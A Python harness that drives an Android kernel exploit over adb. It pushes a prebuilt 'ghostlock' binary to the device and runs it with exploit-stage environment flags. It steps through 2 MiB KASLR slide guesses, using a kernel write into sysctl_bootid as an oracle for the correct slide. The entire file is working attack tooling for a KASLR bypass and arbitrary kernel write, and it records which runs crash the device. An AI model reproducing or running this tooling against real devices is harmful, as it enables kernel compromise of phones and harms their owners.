"""Calibrate the KASLR slide against a readable oracle (sysctl_bootid).

For each 2 MiB adjustment the arm writes our page pointer into sysctl_bootid
(image offset 0x3eeac44).  A surviving run that also changes
/proc/sys/kernel/random/boot_id identifies the correct slide."""
import hashlib
import subprocess
import sys
import time

LOCAL = r"ghostlock-app\build\native\ghostlock"
H = hashlib.sha256(open(LOCAL, 'rb').read()).hexdigest()[:16]
BASE_ENV = ("GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 "
            "GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 "
            "GLK_DRIVE=1 GLK_ARM_CHILD=1 GLK_PARENT_PAGE_OFF=F00 "
            "GLK_TARGET_IMAGE=1 GLK_TARGET_OFF=3eeac44")


def sh(cmd, timeout=200):
    try:
        return subprocess.run(["adb", "shell", cmd], capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return None


def wait_device(rounds=45):
    for _ in range(rounds):
        r = sh("getprop sys.boot_completed", 12)
        if r and (r.stdout or "").strip() == "1":
            return True
        time.sleep(6)
    return False


def boot_id():
    r = sh("cat /proc/sys/kernel/random/boot_id", 30)
    return (r.stdout or "").strip() if r else ""


def push_verify():
    for _ in range(5):
        subprocess.run(["adb", "push", LOCAL, "/data/local/tmp/glkC"], capture_output=True)
        r = sh("sha256sum /data/local/tmp/glkC | cut -c1-16", 40)
        if r and H in (r.stdout or ""):
            return True
        time.sleep(1)
    return False


def main():
    steps = [int(x) for x in sys.argv[1:]] or [-2, -1, 0, 1, 2]
    for k in steps:
        adj = k * 0x200000
        if adj < 0:
            adj += 1 << 64
        if not wait_device() or not push_verify():
            print("device/push unavailable at k=%d" % k)
            return 1
        before = boot_id()
        env = "%s GLK_SLIDE_ADJ=%x" % (BASE_ENV, adj)
        cmd = ("cd /data/local/tmp; chmod 755 glkC; %s timeout 100 ./glkC "
               "--load-prebuilt-profile ./profile.bin" % env)
        r = sh(cmd, 150)
        normal = bool(r and r.returncode == 0)
        time.sleep(5)
        if not wait_device():
            print("k=%-3d -> DIED (no device)" % k, flush=True)
            continue
        after = boot_id()
        if normal and before and after and before == after:
            print("k=%-3d -> SURVIVED, boot_id unchanged" % k, flush=True)
        elif normal:
            print("k=%-3d -> SURVIVED, boot_id CHANGED: %s -> %s" % (k, before, after), flush=True)
            return 0
        else:
            print("k=%-3d -> DIED" % k, flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
